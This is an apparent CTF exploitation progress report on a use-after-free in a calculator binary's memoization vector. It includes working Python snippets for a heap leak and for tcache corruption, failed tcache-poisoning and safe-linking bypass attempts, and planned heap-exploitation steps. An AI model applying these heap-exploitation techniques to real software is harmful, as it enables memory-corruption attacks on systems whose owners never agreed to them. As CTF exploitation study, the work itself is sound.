# Calculator Challenge Analysis Report

**Challenge**: UofTCTF2026 - Calculator (500 points)
**Target**: `nc 34.162.229.67 5000`
**Binary**: `/home/kali/Downloads/UofTCTF2026/pwn/calculator/calc/chall`
**Last Updated**: 2026-01-10

---

## Executive Summary

A Use-After-Free (UAF) vulnerability exists in the calculator's memoization system. We have achieved:
- Reliable heap leak
- Controlled heap corruption (tcache poisoning)
- Identified crash trigger patterns

**Blocking Issue**: Safe-linking in glibc prevents arbitrary allocation. We cannot determine the exact chunk address needed for proper pointer mangling.

---

## 1. Known Facts and Verified Behaviors

### 1.1 Binary Protections
| Protection | Status |
|------------|--------|
| Full RELRO | Enabled |
| PIE | Enabled |
| NX | Enabled |
| Stack Canary | Enabled |
| glibc version | 2.39 (local), unknown (remote) |

### 1.2 Vulnerability Details

**Root Cause**: UAF in `evalAtom()` function at `0x4029c2`

```c
// Vulnerable code flow:
getMemo(&right_expr);                           // Step 1: Get index for right operand
Int128& rax_54 = memo_vec[map[right_expr]];    // Step 2: Save REFERENCE to vector element
getMemo(&left_expr);                            // Step 3: May trigger vector realloc!
eval(..., memo_vec[map[left_expr]], rax_54);   // Step 4: rax_54 is STALE if realloc occurred
```

**Trigger Condition**: When `getMemo` for left operand causes `push_back` that triggers vector reallocation, the previously saved reference `rax_54` points to freed memory.

### 1.3 Confirmed Primitives

| Primitive | Status | Details |
|-----------|--------|---------|
| Heap Leak | **WORKING** | Pattern: `send("TARGET")` then `send("1+2+TARGET")` leaks mangled tcache fd |
| UAF Read | **WORKING** | 128-bit read from offset 0 of freed chunk |
| UAF Write | **WORKING** | 128-bit write to offset 0 of freed chunk |
| Tcache Corruption | **WORKING** | Causes "malloc(): unaligned tcache chunk detected" crash |

### 1.4 Heap Leak Details

```python
def get_heap_leak(p):
    send_expr(p, "77777")           # Create memo entry
    r = send_expr(p, "1+2+77777")   # Trigger UAF read
    # Result contains: expected_result + leaked_value
    # leaked_value is safe-linked: mangled = chunk >> 12
    # Actual chunk address: leak << 12
```

**Leak Format**: The leak is a safe-linked pointer where:
- `leak = next_chunk ^ (current_chunk >> 12)`
- If first in tcache bin (next=0): `leak = current_chunk >> 12`
- Therefore: `chunk_address = leak << 12`

---

## 2. Observed Artifacts and Evidence

### 2.1 Expression Chain Length Behavior

| Chain Length | Behavior | Notes |
|--------------|----------|-------|
| 1-14 additions | Normal result | No leak |
| 15-29 additions | **String data leak** | ASCII from expression substrings |
| 30-34 additions | Leak + continued operation | Heap corruption without immediate crash |
| 35+ additions | **CRASH** | "malloc(): unaligned tcache chunk detected" |

### 2.2 Post-Corruption Behavior

After corruption via `"+".join(["0"] * 33) + f"+{target}"`:

| Operation | Result |
|-----------|--------|
| Simple number ("12345") | Works |
| 1+2 | Works |
| 1+2+3+...+9 (9 additions) | Works |
| 1+2+3+...+10 (10 additions) | **CRASH** |
| Multiplication chains | Works |

**Key Finding**: The corrupted tcache bin is specifically used when doing 10+ additions.

### 2.3 Leak Value Analysis

| Leak Type | Example Value | Interpretation |
|-----------|---------------|----------------|
| Heap (mangled) | `0x5c016c461` | 36-40 bit value, safe-linked fd |
| String data | `0x5d635c5c625c5b26` | ASCII "+1+1+1..." |
| After corruption | `0x59376620e81b` | Modified heap state |

### 2.4 Chunk Size Analysis

```
Vector capacity growth: 1 → 2 → 4 → 8 → 16 → 32 → 64 → 128
Chunk sizes (16 bytes per Int128):
  cap=1  → 0x20 bytes
  cap=2  → 0x30 bytes
  cap=4  → 0x50 bytes
  cap=8  → 0x90 bytes
  cap=16 → 0x110 bytes
  cap=32 → 0x210 bytes
  cap=64 → 0x410 bytes (> tcache max, goes to unsorted bin)
```

---

## 3. Techniques Attempted and Results

### 3.1 Tcache Poisoning (FAILED)

**Approach**: Write controlled address to tcache fd to get arbitrary allocation.

**Scripts**: `exploit_tcache_arb.py`, `exploit_arb_alloc.py`

**Why It Failed**:
- Safe-linking requires: `fd = target ^ (corrupted_chunk >> 12)`
- We don't know `corrupted_chunk` address precisely
- The corruption happens to a chunk allocated during parsing, not our leaked chunk
- Tried brute-forcing offsets 0x0 to 0x5000 - no success

**Evidence**:
```
Offset 0x0: add_10 crashed
Offset 0x30: add_10 crashed
Offset 0xc0: add_10 = ERROR (connection lost)
...all attempts crashed...
```

### 3.2 Libc Leak via Unsorted Bin (FAILED)

**Approach**: Create large allocations (>0x400 bytes) to bypass tcache, free to unsorted bin, UAF read libc pointers.

**Scripts**: `exploit_unsorted_bin.py`, `exploit_libc_final.py`, `exploit_libc_leak.py`

**Why It Failed**:
- Created 64-256 entries to get large vector buffer (0x400-0x1000 bytes)
- Reset frees the buffer (should go to unsorted bin)
- BUT: Our UAF pattern `"1+2+TARGET"` creates SMALL allocations
- The stale reference points to small chunk, not the large freed buffer
- Large buffer is freed but we never read from it

**Evidence**:
```
64 entries: Leak = 0xbbc1c2babfc1b8cd (string data, not libc)
128 entries: Leak = 0xa312a8b51103b21b (garbage, not libc)
256 entries: Leak = 0x5681acf3efcc (heap, not libc)
```

### 3.3 Fill Tcache First (FAILED)

**Approach**: Fill tcache with 7 entries, then 8th free goes to unsorted bin.

**Script**: `exploit_unsorted_bin.py` test 3

**Why It Failed**:
- Same issue - our UAF reads from small allocations
- The freed large buffer isn't what we're reading

### 3.4 Direct Aligned Address Write (FAILED)

**Approach**: Write heap-aligned address directly without safe-linking mangling.

**Script**: `exploit_no_mangle.py`

**Why It Failed**:
- Remote definitely has safe-linking enabled
- All direct writes crash on subsequent add_10

### 3.5 NULL Write to Clear Tcache (PARTIAL)

**Approach**: Write 0 to terminate tcache list.

**Script**: `exploit_null_tcache.py`

**Result**: Writing 0 completes without crash, but add_10 still crashes.

**Analysis**: The safe-linking check still fails because:
- `revealed = 0 ^ (chunk >> 12) = chunk >> 12`
- This is non-zero and unaligned

---

## 4. Invalid Hypotheses and Misdirections

### 4.1 "Write is at offset 16" - INCORRECT
**Initial belief**: UAF write was at offset 16 of freed chunk.
**Correction**: The write is at offset 0 (and 8), covering the full 128-bit Int128 value. This overwrites both tcache fd and key.

### 4.2 "Remote might not have safe-linking" - INCORRECT
**Evidence**: All tcache poisoning attempts crash with alignment errors, confirming safe-linking is active.

### 4.3 "Large allocations go to unsorted bin and we can read them" - INCORRECT
**Reality**: Large buffer is freed correctly, but our UAF pattern reads from DIFFERENT (small) chunks allocated during the `"1+2+TARGET"` expression parsing.

### 4.4 "We can brute-force the chunk offset" - IMPRACTICAL
**Tried**: Offsets 0x0 to 0x5000 in various increments.
**Result**: No working offset found. The chunk address varies with ASLR and heap state.

---

## 5. Remaining Uncertainties

### 5.1 High Priority Questions

1. **Which exact chunk gets corrupted during long chain?**
   - Need to identify the allocation that reuses our freed vector buffer
   - This would give us the chunk address for safe-linking calculation

2. **What's the corrupted tcache bin size?**
   - add_10 uses this bin, but what's the actual size class?
   - Knowing this might help target specific allocations

3. **Can we control WHAT allocates in the freed space?**
   - If we can force a specific object (string, map node) to use the freed buffer
   - We might be able to corrupt that object's internal pointers

### 5.2 Medium Priority Questions

4. **Is there a way to leak the corrupted chunk address?**
   - Maybe through error messages or timing differences?

5. **Can we use the string leak (15-29 additions) for anything useful?**
   - Currently leaks ASCII expression data
   - Maybe with specific expression content, we could leak addresses?

6. **What glibc version is on remote?**
   - Might have slightly different behavior or checks

### 5.3 Low Priority Questions

7. **Are there other vulnerabilities in the binary?**
   - Format string? Integer overflow? Stack buffer overflow?

8. **Can we exploit unordered_map internals?**
   - Bucket pointer corruption?
   - Node next pointer manipulation?

---

## 6. Prioritized Next Steps

### Priority 1: Fix Safe-Linking Issue

**Option A**: Calculate correct nibble from heap leak
```python
heap_leak = get_heap_leak()
required_nibble = heap_leak & 0xf
# The corrupted chunk should have similar (chunk>>12) value
# Try: target = (desired_address & ~0xf) | required_nibble
```

**Option B**: Target tcache_perthread_struct
```python
# tcache struct is at heap_base + 0x10
# If we corrupt counts[bin_idx] to 0, allocations bypass tcache
# This might force unsorted bin usage → libc leak
tcache_struct = (heap_leak << 12 & ~0xffff) + 0x10
```

### Priority 2: Alternative Libc Leak Methods

**Option A**: Force UAF on large chunk
- Need expression pattern that:
  1. Allocates large buffer
  2. Frees it
  3. Reads from it (not from small chunks)

**Option B**: Corrupt std::string data pointer
- If freed buffer is reused for string
- Our write corrupts string's internal pointer
- String operations give arbitrary read

### Priority 3: Identify Corrupted Bin

Test different allocation sizes after corruption:
```python
# After corruption, try allocations of specific sizes
# Whichever crashes → that's the corrupted bin size
sizes_to_test = [0x20, 0x30, 0x40, 0x50, 0x60, 0x80, 0xa0, 0x100, 0x200]
```

### Priority 4: Explore Other Primitives

- Test if we can corrupt vector metadata (size/capacity)
- Test if we can corrupt unordered_map buckets
- Look for other input vectors (different expression patterns)

---

## 7. File Inventory

| Script | Purpose | Status |
|--------|---------|--------|
| `exploit_tcache_arb.py` | Tcache poisoning attempt | Failed - safe-linking |
| `exploit_arb_alloc.py` | Arbitrary allocation | Failed - can't determine chunk addr |
| `exploit_no_mangle.py` | Direct address write | Failed - needs safe-linking |
| `exploit_null_tcache.py` | NULL tcache clear | Partial - still crashes |
| `exploit_unsorted_bin.py` | Libc leak via unsorted | Failed - reads wrong chunk |
| `exploit_libc_final.py` | Various libc leak attempts | Failed - no libc addresses |
| `exploit_libc_leak.py` | Long chain libc leak | Failed - string data only |
| `exploit_identify_bin.py` | Identify corrupted bin | Useful - found add_10 trigger |
| `exploit_post_corruption.py` | Analyze post-corruption | Useful - mapped working ops |
| `exploit_controlled_crash.py` | Crash threshold finding | Useful - found 35 threshold |
| `exploit_string_leak.py` | String data leak analysis | Useful - confirmed string leaks |
| `exploit_long_chain.py` | Long chain behavior | Useful - threshold analysis |

---

## 8. Key Code References

### getMemo Function (0x402849)
```c
if (memo.count(key) == 0) {
    memo[key] = memo_vec.size();
    memo_vec.push_back(Int128(0));  // CAN TRIGGER REALLOC
}
return memo[key];
```

### evalAtom Function (0x4029c2)
```c
// Lines 0x402d7c - 0x402dcb contain the UAF
getMemo(&right_expr);                    // Gets index
Int128& ref = memo_vec[...];             // STALE REFERENCE SAVED
getMemo(&left_expr);                     // CAN REALLOC!
eval(..., memo_vec[...], ref);           // ref IS STALE
```

### Global Variables
- `memo`: std::unordered_map<std::string, uint64_t>
- `memo_vec`: std::vector<Int128>

---

## 9. Commands Quick Reference

```bash
# Run specific exploit
python3 exploit_tcache_arb.py

# Test on remote
python3 exploit_name.py REMOTE

# Local testing (if binary works locally)
python3 exploit_name.py

# Connect manually
nc 34.162.229.67 5000
```

---

## 10. Session Notes

### Working Exploit Pattern (Heap Leak)
```python
p = conn(remote_test=True)
send_expr(p, "77777")
result = send_expr(p, "1+2+77777")
# result contains: 3 + leaked_heap_value
heap_leak = (result - 3) & ((1 << 64) - 1)
chunk_addr = heap_leak << 12
```

### Corruption Pattern
```python
# This corrupts tcache but crashes on add_10
target = some_aligned_address
expr = "+".join(["0"] * 33) + f"+{target}"
send_expr(p, expr)  # Completes
send_expr(p, "1+2+3+4+5+6+7+8+9+10")  # CRASHES
```

---

*Report generated during CTF exploitation session. Update as new findings emerge.*
